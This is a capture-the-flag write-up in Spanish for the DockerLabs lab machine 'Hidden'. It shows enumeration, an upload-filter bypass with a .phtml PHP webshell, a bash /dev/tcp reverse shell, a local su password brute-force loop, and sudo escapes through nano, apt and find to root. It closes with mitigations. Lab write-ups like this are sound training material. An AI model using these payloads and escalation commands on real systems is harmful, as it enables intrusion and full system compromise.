# Hidden — DockerLabs Writeup

**Platform:** DockerLabs | **Difficulty:** mid | **Target IP:** 172.17.0.2

## Descripcion

Laboratorio para practicar la enumeración de recursos ocultos y la escalada de privilegios abusando de sudo.

## Attack chain

**Nmap → Web Enumeration → Gobuster DNS → Subdomain Discovery → File Upload Bypass → PHP RCE → Reverse Shell → Local Brute Force → SSH/Su Access → Sudo Abuse (Nano → APT → Find) → Root**

## 1. Reconocimiento

Escaneo inicial con `nmap`:

```bash
┌──(mariano㉿Kaotic)-[~/Downloads/dockerlabs-machines/03-medio/hidden]
└─$ nmap -sV -sC -p- 172.17.0.2
```

```
PORT   STATE SERVICE VERSION
80/tcp open  http    Apache httpd 2.4.52
|_http-server-header: Apache/2.4.52 (Ubuntu)
|_http-title: Did not follow redirect to http://hidden.lab/
```

Solo el puerto 80 está abierto, y redirige a `http://hidden.lab/`. Agregamos el dominio a `/etc/hosts`:

```bash
echo "172.17.0.2 hidden.lab" | sudo tee -a /etc/hosts
```

## 2. Enumeración web de `hidden.lab`

El sitio es una plantilla HTML de tipo "cafetería" (HTML Codex, Bootstrap). 

![pagina](./images/pagina.png)

Un fuzzing de directorios con gobuster:

```bash
┌──(mariano㉿Kaotic)-[~/Downloads/dockerlabs-machines/03-medio/hidden]
└─$ gobuster dir -u http://hidden.lab/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,txt,html,bak,zip -t 50
```

reveló la estructura típica del template (`index.html`, `about.html`, `menu.html`, etc.) más algunas carpetas interesantes:

```
img                  (Status: 301)
mail                 (Status: 301)
css                  (Status: 301)
lib                  (Status: 301)
js                   (Status: 301)
```

Todas las subcarpetas (`img/`, `css/`, `js/`, `lib/`, `mail/`) tenían **directory listing habilitado**, lo que permitió revisarlas por completo. Dentro de `mail/` se encontró `contact.php`, el script que procesa el formulario de contacto del sitio, pero devolvía **HTTP 500** incluso enviando los campos correctos (`name`, `email`, `subject`, `message`, extraídos de `mail/contact.js`). Tras descartar varias líneas de investigación (PHPMailer expuesto, `.git`, `.env`, backups de `contact.php`, `.htaccess`/`.htpasswd`), ninguna resultó ser el vector de entrada.

Un escaneo con `nikto` y un intento de fuzzing de vhosts por header `Host:` tampoco aportaron nada nuevo — de hecho, el fuzzing de vhosts dio **falsos positivos**: el servidor respondía con un 302 catch-all para *cualquier* `Host` que no existiera, generando ruido en vez de resultados reales.

## 3. Descubrimiento del subdominio real

El fuzzing de vhosts por header HTTP fue un callejón sin salida porque no distingue entre un subdominio real y el comportamiento por defecto del servidor. La forma correcta de abordarlo fue usando **resolución DNS** en vez de fuerza bruta por header:

```bash
┌──(mariano㉿Kaotic)-[~/Downloads/dockerlabs-machines/03-medio/hidden]
└─$ gobuster dns --domain hidden.lab -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt -t 50 --wildcard
```

Este modo sí reveló un subdominio real:

```
dev.hidden.lab ::ffff:172.17.0.2
```

Se agregó a `/etc/hosts`:

```bash
echo "172.17.0.2 dev.hidden.lab" | sudo tee -a /etc/hosts
```

## 4. Enumeración de `dev.hidden.lab`

```bash
┌──(mariano㉿Kaotic)-[~/Downloads/dockerlabs-machines/03-medio/hidden]
└─$ gobuster dir -t 200 -u http://dev.hidden.lab/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,txt,bak,sh,py,js,html -r -b 403,404
```

```
index.html           (Status: 200)
uploads              (Status: 200)
upload.php           (Status: 200)
```

`index.html` mostraba un formulario para **"Subir tu CV en PDF"**, que postea a `upload.php`:

![pagina](./images/subida.png)

```html
<form action="upload.php" method="post" enctype="multipart/form-data">
    <input type="file" id="archivo" name="archivo" accept=".pdf">
    <small>No se permite la subida de archivos .php</small>
</form>
```
Subimos un archivo de prueba .pdf y verificamos que se sube correctamente en la ruta `http://dev.hidden.lab/uploads/`

![pagina](./images/archivos.png)

Revisando el código fuente de `upload.php` (obtenido más tarde, tras conseguir RCE):

```php
<?php
if(isset($_FILES['archivo']) && $_FILES['archivo']['error'] === UPLOAD_ERR_OK) {
    $extension = strtolower(pathinfo($_FILES['archivo']['name'], PATHINFO_EXTENSION));
    if($extension === 'php') {
        echo "No se permite la subida de archivos con extensión .php.";
    } else {
        $ruta = 'uploads/' . basename($_FILES['archivo']['name']);
        if(move_uploaded_file($_FILES['archivo']['tmp_name'], $ruta)) {
            echo "El archivo ha sido subido correctamente.";
        }
    }
}
?>
```

El filtro solo compara la extensión contra la cadena exacta `"php"` — un **blacklist incompleto**, clásico candidato a bypass con extensiones alternativas interpretadas también como PHP por Apache.

## 5. Bypass del filtro y RCE

Se preparó una webshell simple:

```bash
┌──(mariano㉿Kaotic)-[~/Downloads/dockerlabs-machines/03-medio/hidden]
└─$ echo '<?php system($_GET["cmd"]); ?>' > shell.php
```

Y se probaron varias extensiones alternativas:

```bash
┌──(mariano㉿Kaotic)-[~/Downloads/dockerlabs-machines/03-medio/hidden]
└─$ for ext in phtml php5 pht phar; do
  cp shell.php "shell.$ext"
  curl -s -F "archivo=@shell.$ext" http://dev.hidden.lab/upload.php
done
```

Todas subieron correctamente. Al comprobar cuáles se **ejecutaban** como PHP:

```bash
┌──(mariano㉿Kaotic)-[~/Downloads/dockerlabs-machines/03-medio/hidden]
└─$ for ext in phtml php5 pht phar; do
  echo "=== shell.$ext ==="
  curl -s "http://dev.hidden.lab/uploads/shell.$ext?cmd=id"
  echo
done
```

```
=== shell.phtml ===
uid=33(www-data) gid=33(www-data) groups=33(www-data)

=== shell.phar ===
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

`.phtml` y `.phar` se ejecutan como PHP en este servidor → **RCE confirmada como `www-data`**.

Reverse shell:

```bash
curl -s "http://dev.hidden.lab/uploads/shell.phtml?cmd=bash+-c+'bash+-i+>%26+/dev/tcp/172.17.0.1/4444+0>%261'"
```

```bash
nc -lvnp 4444
```

Estabilización de la TTY (no había `python3` disponible en el contenedor):

```bash
script -qc /bin/bash /dev/null
# Ctrl+Z
stty raw -echo; fg
export TERM=xterm
```

## 6. Escalada de privilegios

### 6.1 Enumeración de usuarios

```bash
www-data@03fe86acd0b0:/var/www/dev.hidden.lab/uploads$ cat /etc/passwd | grep -E "sh$"
```

```
root:x:0:0:root:/root:/bin/bash
cafetero:x:1000:1000::/home/cafetero:/bin/sh
john:x:1001:1001::/home/john:/bin/sh
bobby:x:1002:1002::/home/bobby:/bin/sh
```

Revisando el código de `contact.php` y `upload.php` (sin credenciales hardcodeadas) y el crontab (sin tareas custom), no se encontró nada reutilizable directamente. El siguiente paso fue fuerza bruta local.

### 6.2 `www-data` → `cafetero` (fuerza bruta local)

Se reutilizó el propio bug de subida para transferir una wordlist al contenedor (el formulario solo bloquea `.php`, así que un `.txt` pasa sin problema):

```bash
head -n 10000 /usr/share/wordlists/rockyou.txt > /tmp/rockyou_small.txt
curl -s -F "archivo=@/tmp/rockyou_small.txt" http://dev.hidden.lab/upload.php
```

Y se corrió un bucle de fuerza bruta contra `su`:

```bash
www-data@03fe86acd0b0:/var$ while read pass; do echo "$pass" | su cafetero -c "echo SUCCESS $pass" 2>/dev/null && break; done < /var/www/dev.hidden.lab/uploads/rockyou_small.txt
```

```
SUCCESS 123123
```

Contraseña de `cafetero`: **`123123`**.

### 6.3 `cafetero` → `john` (GTFOBins: nano)

```bash
www-data@03fe86acd0b0:/var$ su cafetero
Password: 123123
cafetero@03fe86acd0b0:$ sudo -l
```

```
User cafetero may run the following commands on 03fe86acd0b0:
    (john) NOPASSWD: /usr/bin/nano
```

```bash
cafetero@03fe86acd0b0:$ sudo -u john /usr/bin/nano
```

Dentro de nano: `Ctrl+R` → `Ctrl+X` → se escribe:

```
reset; sh 1>&0 2>&0
```

`Ctrl+R`+`Ctrl+X` abre el prompt de "ejecutar comando" de nano, que corre con los privilegios con los que se invocó nano (en este caso, `john`). `reset` recompone la terminal (nano la deja en un estado no interactivo), y `sh 1>&0 2>&0` abre una shell redirigiendo su salida estándar y de error hacia el mismo descriptor que la entrada estándar, para que la shell resultante sea utilizable de forma interactiva.

```bash
john@03fe86acd0b0:/var$ id
uid=1001(john) gid=1001(john) groups=1001(john)
```

### 6.4 `john` → `bobby` (GTFOBins: apt)

```bash
john@03fe86acd0b0:/var$ sudo -l
```

```
User john may run the following commands on 03fe86acd0b0:
    (bobby) NOPASSWD: /usr/bin/apt
```

```bash
john@03fe86acd0b0:/var$ sudo -u bobby /usr/bin/apt changelog apt
```

`apt changelog` abre la salida en un pager (`less`). Desde el pager:

```
!sh
```
El pager hereda los privilegios de `bobby` (con los que se invocó `apt`), por lo que el `!sh` abre una shell como ese usuario.

```bash
bobby@03fe86acd0b0:/var$ id
uid=1002(bobby) gid=1002(bobby) groups=1002(bobby)
```
### 6.5 `bobby` → `root` (GTFOBins: find)

```bash
bobby@03fe86acd0b0:/var$ sudo -l
```

```
User bobby may run the following commands on 03fe86acd0b0:
    (root) NOPASSWD: /usr/bin/find
```

```bash
bobby@03fe86acd0b0:/var$ sudo find . -exec /bin/sh \; -quit
```

`find` se ejecuta como `root` vía `sudo`. La flag `-exec` le permite ejecutar un comando arbitrario sobre cada resultado encontrado, heredando los privilegios del proceso que invocó `find`. `-quit` detiene la búsqueda tras la primera coincidencia, evitando lanzar una shell por cada archivo.

```bash
script -qc /bin/bash /dev/null
root@03fe86acd0b0:/var# id
uid=0(root) gid=0(root) groups=0(root)
```
# Conclusión

A partir del escaneo inicial con **Nmap**, se identificó un servidor Apache en el puerto `80`. Mediante **Gobuster DNS**, se descubrió el subdominio `dev.hidden.lab`, donde un formulario de subida de archivos presentaba un filtro de extensiones incompleto. Su bypass permitió obtener **RCE** mediante un archivo `.phtml`, consiguiendo acceso inicial como `www-data`.

Posteriormente, mediante fuerza bruta local, se obtuvo la contraseña de `cafetero`, iniciando una cadena de escalada de privilegios mediante permisos **sudo mal configurados**. Abusando de `nano` se obtuvo acceso como `john`, mediante `apt` como `bobby` y, finalmente, utilizando `find` con privilegios de root, se consiguió acceso completo al sistema.

En conclusión, esta máquina combina una vulnerabilidad en la subida de archivos con una cadena de escalada de privilegios basada en permisos sudo excesivos, demostrando cómo una aplicación web vulnerable puede convertirse en el punto de entrada para comprometer completamente un sistema.

| Vulnerabilidad / Técnica | Impacto | Mitigación |
|---|---|---|
| **Filtro de extensiones incompleto en la subida de archivos** | Permite subir archivos ejecutables mediante extensiones alternativas e incluso obtener RCE. | Utilizar listas de extensiones permitidas, validar el contenido MIME real y almacenar los archivos fuera del directorio público. |
| **Fuerza bruta local contra `su`** | Permite obtener acceso a otros usuarios mediante contraseñas débiles. | Utilizar contraseñas robustas, limitar los intentos de autenticación y aplicar políticas de bloqueo. |
| **Permisos sudo sobre `nano` y `apt`** | Permiten ejecutar comandos arbitrarios con los privilegios de otros usuarios. | Restringir los permisos sudo a comandos estrictamente necesarios y evitar binarios que permitan escapar a una shell. |
| **Permisos sudo sobre `find`** | Permiten ejecutar una shell con privilegios de root mediante la opción `-exec`. | Eliminar permisos sudo innecesarios y aplicar el principio de mínimo privilegio. |

## Recomendaciones generales

- Implementar validaciones seguras en los formularios de subida de archivos, evitando depender únicamente de la extensión.
- Almacenar los archivos subidos fuera del directorio web y deshabilitar su ejecución.
- Utilizar contraseñas robustas y evitar credenciales débiles o reutilizadas entre usuarios.
- Auditar periódicamente las configuraciones de `sudoers` y los permisos asignados a cada usuario.
- Aplicar el principio de mínimo privilegio para reducir las posibilidades de escalada de privilegios.
